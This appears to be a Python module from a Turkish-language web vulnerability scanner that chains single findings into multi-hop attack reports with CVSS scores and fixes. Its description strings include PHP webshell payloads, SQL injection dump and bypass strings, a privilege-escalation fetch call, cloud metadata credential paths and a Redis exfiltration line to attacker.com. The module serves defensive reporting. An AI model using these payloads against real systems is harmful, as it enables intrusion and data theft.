"""Zincir tespit kurallari: ChainRule (ABC, Strateji deseni) ve 10 somut 2/3/4-hop kural.

websecure.core.chain_reactor paketinin parçası (O3 bölme; davranış değişmedi)."""
from __future__ import annotations

from abc import ABC
from abc import abstractmethod
from typing import Dict
from typing import List
from typing import Optional
from websecure.core.chain_reactor._model import (
    CVSSChainCalculator,
    ChainEdge,
    ChainFinding,
    ChainNode,
    ChainPath,
    ExploitGraph,
    _keywords_in_raw,
)


# -----------------------------------------------------------------------------
# ChainRule — Soyut Kural Sınıfı (Template Method + Strategy)
# -----------------------------------------------------------------------------

class ChainRule(ABC):
    """
    Her zincir kural sınıfı bu soyut sınıfı implement eder.

    REQUIRED_TYPES : Bu kural için zorunlu bulgu tipleri
    CHAIN_ID       : Benzersiz kural kimliği
    PRIORITY       : Düşük = daha önce çalıştırılır
    """

    REQUIRED_TYPES: List[str] = []
    CHAIN_ID: str = "base_chain"
    PRIORITY: int = 50

    @abstractmethod
    def apply(
        self,
        graph: ExploitGraph,
        nodes_by_type: Dict[str, List[ChainNode]],
    ) -> List[ChainFinding]:
        ...

    # -- Yardımcı metotlar ------------------------------------------------

    def _missing_types(self, nodes_by_type: Dict[str, List[ChainNode]]) -> List[str]:
        return [t for t in self.REQUIRED_TYPES if not nodes_by_type.get(t)]

    def _to_finding(
        self,
        chain_id:    str,
        title:       str,
        description: str,
        severity:    str,
        confidence:  str,
        nodes:       List[ChainNode],
        cvss_score:  Optional[float] = None,
        cvss_vector: str = "",
        url:         str = "",
        remediation: str = "",
        path:        Optional[ChainPath] = None,
    ) -> ChainFinding:
        if cvss_score is None:
            cvss_score = CVSSChainCalculator.combined([n.cvss for n in nodes])
        # Auto-generate path from nodes so phase_chain_reactor() doesn't skip this finding
        if path is None and nodes:
            path = ChainPath(
                node_ids=[n.node_id for n in nodes],
                edges=[],
                combined_cvss=cvss_score,
                impact_label=severity,
            )
        return ChainFinding(
            chain_id=chain_id,
            title=title,
            description=description,
            severity=severity,
            confidence=confidence,
            cvss_score=cvss_score,
            cvss_vector=cvss_vector or CVSSChainCalculator.vector_string(),
            url=url or (nodes[0].url if nodes else ""),
            nodes=nodes,
            path=path,
            remediation=remediation,
        )


# -----------------------------------------------------------------------------
# 2-Hop Chain Rules
# -----------------------------------------------------------------------------

class XSSCSRFATOChain(ChainRule):
    """XSS + CSRF -> Account Takeover (2-hop)."""

    REQUIRED_TYPES = ["xss", "csrf"]
    CHAIN_ID = "xss_csrf_ato"
    PRIORITY = 10

    def apply(self, graph, nodes_by_type):
        xss_nodes  = nodes_by_type.get("xss", [])
        csrf_nodes = [n for n in nodes_by_type.get("csrf", []) if n.severity_rank >= 3]

        if not xss_nodes or not csrf_nodes:
            return []

        for xn in xss_nodes[:3]:
            for cn in csrf_nodes[:3]:
                graph.add_edge(ChainEdge(xn.node_id, cn.node_id, "amplifies", 1.3))

        best_xss  = max(xss_nodes,  key=lambda n: n.cvss)
        best_csrf = max(csrf_nodes, key=lambda n: n.cvss)
        cvss = CVSSChainCalculator.combined([best_xss.cvss, best_csrf.cvss], [1.3])

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="Zincir Saldırı: XSS + CSRF -> Hesap Ele Geçirme (ATO)",
            description=(
                "**Tespit Edilen Kritik Zincir: Account Takeover**\n\n"
                "**Adım 1 — XSS (Çapraz Site Komut Dosyası)**\n"
                f"  URL: `{best_xss.url}`\n"
                "  Saldırgan kurban tarayıcısında kötü amaçlı JavaScript çalıştırabilir.\n\n"
                "**Adım 2 — CSRF (Çapraz Site İstek Sahteciliği)**\n"
                f"  URL: `{best_csrf.url}`\n"
                "  Şifre değiştirme / e-posta değiştirme gibi hassas işlemler CSRF"
                " korumasından yoksun.\n\n"
                "**Exploit Akışı**\n"
                "  XSS payload'ı -> kurban tarayıcısında çalışır -> CSRF isteği oluşturur\n"
                "  -> kurban kimliğiyle şifre değiştirme isteği gönderilir -> hesap ele geçirilir.\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="Critical",
            confidence="High",
            nodes=[best_xss, best_csrf],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                user_interaction="R", scope="C",
                confidentiality="H", integrity="H", availability="L",
            ),
            remediation=(
                "1. XSS için Content-Security-Policy (CSP) uygulayın.\n"
                "2. Tüm state-changing endpoint'lerde CSRF token zorunlu kılın.\n"
                "3. Cookie'lere SameSite=Strict politikası uygulayın."
            ),
        )]


class InfoDisclosureIDORChain(ChainRule):
    """Info Disclosure + IDOR -> Mass Data Leak (2-hop)."""

    REQUIRED_TYPES = ["disclosure", "idor"]
    CHAIN_ID = "info_idor_mass_leak"
    PRIORITY = 20

    def apply(self, graph, nodes_by_type):
        leak_nodes = nodes_by_type.get("disclosure", [])
        idor_nodes = nodes_by_type.get("idor", [])

        if not leak_nodes or not idor_nodes:
            return []

        for ln in leak_nodes[:3]:
            for idn in idor_nodes[:3]:
                graph.add_edge(ChainEdge(ln.node_id, idn.node_id, "enables", 1.2))

        best_leak = max(leak_nodes, key=lambda n: n.cvss)
        best_idor = max(idor_nodes, key=lambda n: n.cvss)
        cvss = CVSSChainCalculator.combined([best_leak.cvss, best_idor.cvss], [1.2])

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="Zincir Saldırı: Bilgi Sızıntısı + IDOR -> Toplu Veri İhlali",
            description=(
                "**Tespit Edilen Yüksek Riskli Zincir: Mass Data Leak**\n\n"
                "**Adım 1 — Bilgi Sızıntısı**\n"
                f"  URL: `{best_leak.url}`\n"
                "  API yanıtları dahili kullanıcı ID'lerini / path'leri açığa çıkarıyor.\n\n"
                "**Adım 2 — IDOR (Güvensiz Doğrudan Nesne Referansı)**\n"
                f"  URL: `{best_idor.url}`\n"
                "  ID tabanlı erişim kontrolü kırık; başka kullanıcıların verilerine erişilebilir.\n\n"
                "**Exploit Akışı**\n"
                "  Sızdırılan ID listesi -> IDOR endpoint'i üzerinden sistematik enumeration\n"
                "  -> tüm kullanıcı kayıtlarının toplu olarak çekilmesi.\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="High",
            confidence="Medium",
            nodes=[best_leak, best_idor],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                scope="U", confidentiality="H", integrity="L", availability="N",
            ),
            remediation=(
                "1. API yanıtlarından internal ID'leri kaldırın; UUID kullanın.\n"
                "2. Her nesne erişiminde oturum sahibi doğrulaması yapın.\n"
                "3. Rate limiting ile ID enumeration saldırılarını önleyin."
            ),
        )]


class SSRFCloudCompromiseChain(ChainRule):
    """SSRF + Cloud Metadata -> Full Cloud Infrastructure Compromise (2-hop)."""

    REQUIRED_TYPES = ["ssrf"]
    CHAIN_ID = "ssrf_cloud_compromise"
    PRIORITY = 10

    _CLOUD_KEYWORDS = [
        "169.254.169.254", "metadata", "aws", "iam", "gcp",
        "compute", "instance-id", "azure", "imds", "alibaba",
    ]

    def apply(self, graph, nodes_by_type):
        cloud_ssrf = [
            n for n in nodes_by_type.get("ssrf", [])
            if _keywords_in_raw(n.raw, self._CLOUD_KEYWORDS)
        ]
        if not cloud_ssrf:
            return []

        best = max(cloud_ssrf, key=lambda n: n.cvss)
        cvss = CVSSChainCalculator.combined([best.cvss], [1.5])

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="Zincir Saldırı: SSRF -> Cloud Metadata -> Altyapı Ele Geçirme",
            description=(
                "**Tespit Edilen Kritik Zincir: Cloud Infrastructure Compromise**\n\n"
                "**Adım 1 — SSRF (Sunucu Taraflı İstek Sahteciliği)**\n"
                f"  URL: `{best.url}`\n"
                "  Uygulama keyfi URL'lere istek gönderiyor.\n\n"
                "**Adım 2 — Cloud Metadata Erişimi**\n"
                "  `http://169.254.169.254/latest/meta-data/iam/security-credentials/`\n"
                "  AWS IMDSv1 üzerinden geçici IAM kimlik bilgileri (AccessKeyId +"
                " SecretAccessKey + Token) okunuyor.\n\n"
                "**Adım 3 — Tam Altyapı Kontrolü**\n"
                "  Elde edilen IAM credential'ları ile S3, EC2, Lambda, RDS ve tüm"
                " bulut kaynakları ele geçirilir.\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="Critical",
            confidence="High",
            nodes=[best],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                attack_vector="N", scope="C",
                confidentiality="H", integrity="H", availability="H",
            ),
            url=best.url,
            remediation=(
                "1. IMDSv2 (token tabanlı metadata) zorunlu hale getirin.\n"
                "2. SSRF koruması için URL allowlist uygulayın.\n"
                "3. Ağ katmanında 169.254.169.254'e erişimi engelleyin."
            ),
        )]


class OpenRedirectXSSPhishingChain(ChainRule):
    """Open Redirect + XSS -> Trust-Based Phishing (2-hop)."""

    REQUIRED_TYPES = ["redirect", "xss"]
    CHAIN_ID = "open_redirect_xss_phishing"
    PRIORITY = 30

    def apply(self, graph, nodes_by_type):
        redirect_nodes = nodes_by_type.get("redirect", [])
        xss_nodes      = nodes_by_type.get("xss", [])

        if not redirect_nodes or not xss_nodes:
            return []

        best_r = redirect_nodes[0]
        best_x = xss_nodes[0]
        graph.add_edge(ChainEdge(best_r.node_id, best_x.node_id, "amplifies", 1.1))
        cvss = CVSSChainCalculator.combined([best_r.cvss, best_x.cvss], [1.1])

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="Zincir Saldırı: Open Redirect + XSS -> Gelişmiş Kimlik Avı",
            description=(
                "**Tespit Edilen Yüksek Riskli Zincir: Trust-Based Phishing**\n\n"
                "**Adım 1 — Open Redirect**\n"
                f"  URL: `{best_r.url}`\n"
                "  Geçerli domain keyfi hedeflere yönlendiriyor.\n\n"
                "**Adım 2 — XSS**\n"
                f"  URL: `{best_x.url}`\n"
                "  JavaScript çalıştırma kapasitesi mevcut.\n\n"
                "**Exploit Akışı**\n"
                "  Güvenilir domain linki -> kurbanı sahte giriş sayfasına yönlendirir\n"
                "  VEYA XSS ile trusted redirect üzerinde sahte form overlay'i oluşturulur.\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="High",
            confidence="Medium",
            nodes=[best_r, best_x],
            cvss_score=cvss,
            remediation=(
                "1. Redirect URL'lerini allowlist ile doğrulayın.\n"
                "2. XSS için output encoding ve Content-Security-Policy uygulayın."
            ),
        )]


class UploadLFIRCEChain(ChainRule):
    """File Upload + LFI -> Remote Code Execution (2-hop)."""

    REQUIRED_TYPES = ["upload", "lfi"]
    CHAIN_ID = "upload_lfi_rce"
    PRIORITY = 10

    def apply(self, graph, nodes_by_type):
        upload_nodes = nodes_by_type.get("upload", [])
        lfi_nodes    = nodes_by_type.get("lfi", [])

        if not upload_nodes or not lfi_nodes:
            return []

        best_up  = max(upload_nodes, key=lambda n: n.cvss)
        best_lfi = max(lfi_nodes,    key=lambda n: n.cvss)
        graph.add_edge(ChainEdge(best_up.node_id, best_lfi.node_id, "enables", 1.4))
        cvss = CVSSChainCalculator.combined([best_up.cvss, best_lfi.cvss], [1.4])

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="Zincir Saldırı: Dosya Yükleme + LFI -> Uzaktan Kod Yürütme",
            description=(
                "**Tespit Edilen Kritik Zincir: RCE via Upload + LFI**\n\n"
                "**Adım 1 — Dosya Yükleme**\n"
                f"  URL: `{best_up.url}`\n"
                "  PHP/JSP/ASP webshell, resim uzantısıyla (.jpg) yüklenebilir.\n\n"
                "**Adım 2 — LFI (Yerel Dosya Dahil Etme)**\n"
                f"  URL: `{best_lfi.url}`\n"
                "  Sunucu keyfi yerel dosyaları include ediyor.\n\n"
                "**Adım 3 — RCE**\n"
                "  LFI ile yüklenen webshell dosyası include edilir -> PHP yorumlar -> OS komutu çalışır.\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="Critical",
            confidence="High",
            nodes=[best_up, best_lfi],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                scope="C", confidentiality="H", integrity="H", availability="H",
            ),
            remediation=(
                "1. Yüklenen dosyaları web root dışına kaydedin.\n"
                "2. Include parametrelerini whitelist ile kısıtlayın.\n"
                "3. Yüklenen dosyalara çalıştırma izni vermeyin."
            ),
        )]


# -----------------------------------------------------------------------------
# 3-Hop Chain Rules
# -----------------------------------------------------------------------------

class LFILogPoisoningRCEChain(ChainRule):
    """LFI -> Log Poisoning -> RCE — Tam Otomatik 3-Hop Zincir."""

    REQUIRED_TYPES = ["lfi"]
    CHAIN_ID = "lfi_log_poison_rce"
    PRIORITY = 5

    _LOG_PATHS = [
        "/var/log/apache2/access.log",
        "/var/log/nginx/access.log",
        "/var/log/apache/access.log",
        "/proc/self/environ",
        "/var/log/auth.log",
        "/var/log/mail.log",
        "/usr/local/apache/log/access_log",
        "/var/log/httpd/access_log",
    ]

    def apply(self, graph, nodes_by_type):
        lfi_nodes = nodes_by_type.get("lfi", [])
        if not lfi_nodes:
            return []

        best = max(lfi_nodes, key=lambda n: n.cvss)

        # Zincir için ara düğümler oluştur
        poison_id = f"log_poison_{best.node_id}"
        rce_id    = f"rce_lp_{best.node_id}"

        poison_node = ChainNode(
            node_id=poison_id, vuln_type="log_poisoning",
            severity="High", cvss=7.5, url=best.url,
            raw={"type": "Log Poisoning (Zincir Ara Düğüm)", "url": best.url},
        )
        rce_node = ChainNode(
            node_id=rce_id, vuln_type="rce",
            severity="Critical", cvss=9.8, url=best.url,
            raw={"type": "RCE via LFI+LogPoison (Zincir Sonuç)", "url": best.url},
        )

        graph.add_node(poison_node)
        graph.add_node(rce_node)
        graph.add_edge(ChainEdge(best.node_id, poison_id, "enables",   1.5))
        graph.add_edge(ChainEdge(poison_id,    rce_id,    "enables",   1.4))

        cvss = CVSSChainCalculator.combined(
            [best.cvss, 7.5, 9.8], [1.5, 1.4]
        )
        log_list = "\n".join(f"  - `{p}`" for p in self._LOG_PATHS[:5])

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="3-Hop Zincir: LFI -> Log Poisoning -> Uzaktan Kod Yürütme",
            description=(
                "**Tespit Edilen Kritik 3-Adımlı Zincir: LFI->RCE**\n\n"
                "**Adım 1 — LFI (Yerel Dosya Dahil Etme)**\n"
                f"  URL: `{best.url}`\n"
                "  Sunucu, kullanıcıdan gelen path parametresiyle yerel dosyaları include ediyor.\n\n"
                "**Adım 2 — Log Poisoning (Log Zehirleme)**\n"
                "  User-Agent header'ına PHP webshell payload'ı enjekte ediliyor:\n"
                "  ```\n"
                "  User-Agent: <?php system($_GET['cmd']); ?>\n"
                "  ```\n"
                "  Bu değer access.log dosyasına yazılıyor. Hedef log yolları:\n"
                f"{log_list}\n\n"
                "**Adım 3 — RCE (Uzaktan Kod Yürütme)**\n"
                "  LFI ile log dosyası include edilir -> PHP kodu yorumlanır -> OS komutu çalışır:\n"
                f"  `{best.url}?file=/var/log/apache2/access.log&cmd=id`\n"
                "  Çıktı: `uid=33(www-data) gid=33(www-data)`\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="Critical",
            confidence="High",
            nodes=[best, poison_node, rce_node],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                attack_vector="N", attack_complexity="L",
                scope="C", confidentiality="H", integrity="H", availability="H",
            ),
            url=best.url,
            remediation=(
                "1. Dosya include parametrelerini whitelist ile kısıtlayın.\n"
                "2. Tüm dış girdileri log yazılmadan önce escape edin.\n"
                "3. `allow_url_include = Off` PHP yapılandırması uygulayın.\n"
                "4. Log dosyalarına web üzerinden erişimi engelleyin."
            ),
        )]


class XSSCSRFPrivEscChain(ChainRule):
    """XSS -> CSRF -> Privilege Escalation — 3-Hop."""

    REQUIRED_TYPES = ["xss", "csrf"]
    CHAIN_ID = "xss_csrf_privesc"
    PRIORITY = 10

    def apply(self, graph, nodes_by_type):
        xss_nodes  = nodes_by_type.get("xss", [])
        csrf_nodes = nodes_by_type.get("csrf", [])

        if not xss_nodes or not csrf_nodes:
            return []

        best_xss  = max(xss_nodes,  key=lambda n: n.cvss)
        best_csrf = max(csrf_nodes, key=lambda n: n.cvss)

        privesc_id = f"privesc_{best_csrf.node_id}"
        privesc_node = ChainNode(
            node_id=privesc_id, vuln_type="privilege_escalation",
            severity="Critical", cvss=9.8, url=best_csrf.url,
            raw={"type": "Privilege Escalation (Zincir Sonuç)", "url": best_csrf.url},
        )

        graph.add_node(privesc_node)
        graph.add_edge(ChainEdge(best_xss.node_id,  best_csrf.node_id, "enables",   1.3))
        graph.add_edge(ChainEdge(best_csrf.node_id, privesc_id,         "amplifies", 1.4))

        cvss = CVSSChainCalculator.combined(
            [best_xss.cvss, best_csrf.cvss, 9.8], [1.3, 1.4]
        )

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="3-Hop Zincir: XSS -> CSRF -> Ayrıcalık Yükseltme",
            description=(
                "**Tespit Edilen Kritik 3-Adımlı Zincir: PrivEsc**\n\n"
                "**Adım 1 — XSS**\n"
                f"  URL: `{best_xss.url}`\n"
                "  Kötü amaçlı script kurban tarayıcısında çalıştırılıyor.\n\n"
                "**Adım 2 — CSRF**\n"
                f"  URL: `{best_csrf.url}`\n"
                "  XSS payload'ı kurban adına admin endpoint'ine CSRF isteği gönderiyor:\n"
                "  ```javascript\n"
                "  fetch('/admin/users/promote', {\n"
                "    method: 'POST',\n"
                "    body: 'user_id=attacker_id&role=admin',\n"
                "    credentials: 'include'\n"
                "  });\n"
                "  ```\n\n"
                "**Adım 3 — Ayrıcalık Yükseltme**\n"
                "  Saldırgan hesabı admin rolüne yükseltilir.\n"
                "  Tüm kullanıcı verileri ve admin fonksiyonlarına tam erişim sağlanır.\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="Critical",
            confidence="High",
            nodes=[best_xss, best_csrf, privesc_node],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                user_interaction="R", scope="C",
                confidentiality="H", integrity="H", availability="L",
            ),
            url=best_xss.url,
            remediation=(
                "1. Tüm admin endpoint'lerinde CSRF token zorunlu kılın.\n"
                "2. Admin işlemler için yeniden kimlik doğrulama isteyin.\n"
                "3. XSS için input sanitization ve CSP uygulayın.\n"
                "4. Origin / Referer header kontrolü yapın."
            ),
        )]


class SSRFLateralMovementChain(ChainRule):
    """SSRF -> Internal Service Discovery -> Lateral Movement — 3-Hop."""

    REQUIRED_TYPES = ["ssrf"]
    CHAIN_ID = "ssrf_lateral_movement"
    PRIORITY = 15

    _INTERNAL_KEYWORDS = [
        "192.168.", "10.", "172.16.", "localhost", "127.0.0.1",
        "redis", "elasticsearch", "mongodb", "mysql", "postgres",
        "docker", "kubernetes", "k8s", "consul", "etcd",
    ]

    def apply(self, graph, nodes_by_type):
        internal_ssrf = [
            n for n in nodes_by_type.get("ssrf", [])
            if _keywords_in_raw(n.raw, self._INTERNAL_KEYWORDS)
        ]
        if not internal_ssrf:
            return []

        best = max(internal_ssrf, key=lambda n: n.cvss)

        disc_id    = f"int_disc_{best.node_id}"
        lateral_id = f"lateral_{best.node_id}"

        disc_node = ChainNode(
            node_id=disc_id, vuln_type="internal_discovery",
            severity="High", cvss=7.5, url=best.url,
            raw={"type": "İç Servis Keşfi (Zincir Ara Düğüm)"},
        )
        lateral_node = ChainNode(
            node_id=lateral_id, vuln_type="lateral_movement",
            severity="Critical", cvss=9.0, url=best.url,
            raw={"type": "Yanal Hareket (Zincir Sonuç)"},
        )

        graph.add_node(disc_node)
        graph.add_node(lateral_node)
        graph.add_edge(ChainEdge(best.node_id, disc_id,    "enables", 1.3))
        graph.add_edge(ChainEdge(disc_id,      lateral_id, "enables", 1.4))

        cvss = CVSSChainCalculator.combined([best.cvss, 7.5, 9.0], [1.3, 1.4])

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="3-Hop Zincir: SSRF -> İç Servis Keşfi -> Yanal Hareket",
            description=(
                "**Tespit Edilen Kritik 3-Adımlı Zincir: Lateral Movement**\n\n"
                "**Adım 1 — SSRF**\n"
                f"  URL: `{best.url}`\n"
                "  Uygulama iç ağa istek gönderiyor.\n\n"
                "**Adım 2 — İç Servis Keşfi**\n"
                "  SSRF ile iç ağdaki auth gerektirmeyen servisler taranıyor:\n"
                "  - Redis :6379  -> `*1\\r\\n$4\\r\\nINFO\\r\\n`\n"
                "  - Elasticsearch :9200  -> `/_cat/indices`\n"
                "  - Docker API :2375  -> `/containers/json`\n"
                "  - Kubernetes API :6443 -> `/api/v1/pods`\n\n"
                "**Adım 3 — Yanal Hareket**\n"
                "  - Redis: `SLAVEOF attacker.com 6379` -> tüm veri exfil\n"
                "  - Elasticsearch: index dump -> kullanıcı verileri\n"
                "  - Docker: container exec -> host pivot\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="Critical",
            confidence="High",
            nodes=[best, disc_node, lateral_node],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                attack_vector="N", scope="C",
                confidentiality="H", integrity="H", availability="H",
            ),
            url=best.url,
            remediation=(
                "1. SSRF için çıkış URL'lerini allowlist ile kısıtlayın.\n"
                "2. İç servislere kimlik doğrulama zorunlu kılın.\n"
                "3. Network segmentation ile iç servis portlarını izole edin.\n"
                "4. Güvenlik duvarı kuralları ile iç port erişimini engelleyin."
            ),
        )]


# -----------------------------------------------------------------------------
# 4-Hop Chain Rules
# -----------------------------------------------------------------------------

class SQLiCredDumpATOChain(ChainRule):
    """SQLi -> Credential Dump -> Password Reuse -> Account Takeover — 4-Hop."""

    REQUIRED_TYPES = ["sqli"]
    CHAIN_ID = "sqli_cred_dump_ato"
    PRIORITY = 5

    def apply(self, graph, nodes_by_type):
        sqli_nodes = nodes_by_type.get("sqli", [])
        if not sqli_nodes:
            return []

        best = max(sqli_nodes, key=lambda n: n.cvss)

        dump_id  = f"cred_dump_{best.node_id}"
        reuse_id = f"pw_reuse_{best.node_id}"
        ato_id   = f"ato_{best.node_id}"

        dump_node = ChainNode(
            node_id=dump_id, vuln_type="credential_dump",
            severity="High", cvss=8.0, url=best.url,
            raw={"type": "Kimlik Bilgisi Dökümü (Zincir)"},
        )
        reuse_node = ChainNode(
            node_id=reuse_id, vuln_type="password_reuse",
            severity="High", cvss=8.0, url=best.url,
            raw={"type": "Parola Tekrar Kullanımı (Zincir)"},
        )
        ato_node = ChainNode(
            node_id=ato_id, vuln_type="account_takeover",
            severity="Critical", cvss=9.5, url=best.url,
            raw={"type": "Hesap Ele Geçirme (Zincir Sonuç)"},
        )

        for node in [dump_node, reuse_node, ato_node]:
            graph.add_node(node)

        graph.add_edge(ChainEdge(best.node_id, dump_id,  "enables", 1.5))
        graph.add_edge(ChainEdge(dump_id,      reuse_id, "enables", 1.3))
        graph.add_edge(ChainEdge(reuse_id,     ato_id,   "enables", 1.2))

        cvss = CVSSChainCalculator.combined(
            [best.cvss, 8.0, 8.0, 9.5], [1.5, 1.3, 1.2]
        )

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="4-Hop Zincir: SQLi -> Kimlik Bilgisi Dökümü -> Parola Tekrar Kullanımı -> ATO",
            description=(
                "**Tespit Edilen Kritik 4-Adımlı Zincir**\n\n"
                "**Adım 1 — SQL Injection**\n"
                f"  URL: `{best.url}`\n"
                "  Veritabanına keyfi SQL sorgusu gönderilebilir.\n\n"
                "**Adım 2 — Kimlik Bilgisi Dökümü**\n"
                "  ```sql\n"
                "  ' UNION SELECT username, password, email FROM users--\n"
                "  ```\n"
                "  Hash'ler (MD5/SHA1/bcrypt) offline kırılır.\n\n"
                "**Adım 3 — Parola Tekrar Kullanımı**\n"
                "  Kırılan parolalar test edilir: Gmail, SSH, admin panel, VPN, GitHub.\n"
                "  Credential Stuffing araçları: Hydra, Burp Intruder, Snipr.\n\n"
                "**Adım 4 — Hesap Ele Geçirme**\n"
                "  Admin / yönetici hesaplarına giriş yapılır.\n"
                "  Tam sistem kontrolü, tüm kullanıcı verilerine erişim.\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="Critical",
            confidence="High",
            nodes=[best, dump_node, reuse_node, ato_node],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                attack_vector="N", attack_complexity="L",
                scope="C", confidentiality="H", integrity="H", availability="H",
            ),
            url=best.url,
            remediation=(
                "1. Tüm SQL sorgularında parameterized queries kullanın.\n"
                "2. Veritabanı kullanıcısını minimum ayrıcalıkla yapılandırın.\n"
                "3. Parola hash'leme için bcrypt / Argon2 kullanın.\n"
                "4. Çok faktörlü kimlik doğrulama (MFA) zorunlu hale getirin.\n"
                "5. Credential stuffing koruması için rate limiting uygulayın."
            ),
        )]


class SQLiAdminFileWriteRCEChain(ChainRule):
    """SQLi -> Admin Bypass -> MySQL OUTFILE -> RCE — 4-Hop."""

    REQUIRED_TYPES = ["sqli"]
    CHAIN_ID = "sqli_admin_filewrite_rce"
    PRIORITY = 8

    def apply(self, graph, nodes_by_type):
        sqli_nodes = nodes_by_type.get("sqli", [])
        # Sadece High/Critical SQLi için uygula
        critical_sqli = [n for n in sqli_nodes if n.severity_rank >= 4]
        if not critical_sqli:
            return []

        best = max(critical_sqli, key=lambda n: n.cvss)

        admin_id = f"admin_bypass_{best.node_id}"
        write_id = f"file_write_{best.node_id}"
        rce_id   = f"rce_fw_{best.node_id}"

        admin_node = ChainNode(admin_id, "admin_bypass",    "Critical", 9.0, best.url,
                               {"type": "Admin Panel Bypass (Zincir)"})
        write_node = ChainNode(write_id, "file_write",      "Critical", 9.0, best.url,
                               {"type": "MySQL OUTFILE Webshell Yazma (Zincir)"})
        rce_node   = ChainNode(rce_id,   "rce",             "Critical", 9.8, best.url,
                               {"type": "RCE via SQLi OUTFILE (Zincir Sonuç)"})

        for node in [admin_node, write_node, rce_node]:
            graph.add_node(node)

        graph.add_edge(ChainEdge(best.node_id, admin_id, "enables", 1.3))
        graph.add_edge(ChainEdge(admin_id,     write_id, "enables", 1.4))
        graph.add_edge(ChainEdge(write_id,     rce_id,   "enables", 1.5))

        cvss = CVSSChainCalculator.combined(
            [best.cvss, 9.0, 9.0, 9.8], [1.3, 1.4, 1.5]
        )

        return [self._to_finding(
            chain_id=self.CHAIN_ID,
            title="4-Hop Zincir: SQLi -> Admin Bypass -> Dosya Yazma -> RCE",
            description=(
                "**Tespit Edilen Kritik 4-Adımlı Zincir: SQLi->RCE**\n\n"
                "**Adım 1 — SQL Injection**\n"
                f"  URL: `{best.url}`\n"
                "  Union/Error tabanlı SQLi tespit edildi.\n\n"
                "**Adım 2 — Admin Bypass**\n"
                "  SQLi ile admin credentials dump edilir, admin paneline giriş yapılır:\n"
                "  `' OR '1'='1'--` veya credential dump -> şifre kırma yöntemiyle.\n\n"
                "**Adım 3 — MySQL OUTFILE Dosya Yazma**\n"
                "  ```sql\n"
                "  SELECT '<?php system($_GET[\"cmd\"]); ?>'\n"
                "  INTO OUTFILE '/var/www/html/shell.php'\n"
                "  ```\n"
                "  Web root'a PHP webshell yazılır.\n\n"
                "**Adım 4 — RCE**\n"
                "  `https://target.com/shell.php?cmd=id`\n"
                "  -> `uid=33(www-data) gid=33(www-data) groups=33(www-data)`\n\n"
                f"**Birleşik CVSS**: {cvss}"
            ),
            severity="Critical",
            confidence="Medium",
            nodes=[best, admin_node, write_node, rce_node],
            cvss_score=cvss,
            cvss_vector=CVSSChainCalculator.vector_string(
                attack_vector="N", scope="C",
                confidentiality="H", integrity="H", availability="H",
            ),
            url=best.url,
            remediation=(
                "1. Parameterized queries ile SQLi'yi tamamen ortadan kaldırın.\n"
                "2. MySQL kullanıcısına FILE privilege vermeyin.\n"
                "3. Web root dizinine MySQL'in yazma yetkisi bulunmamalı.\n"
                "4. `secure_file_priv` MySQL parametresiyle dosya yazma kısıtlayın."
            ),
        )]
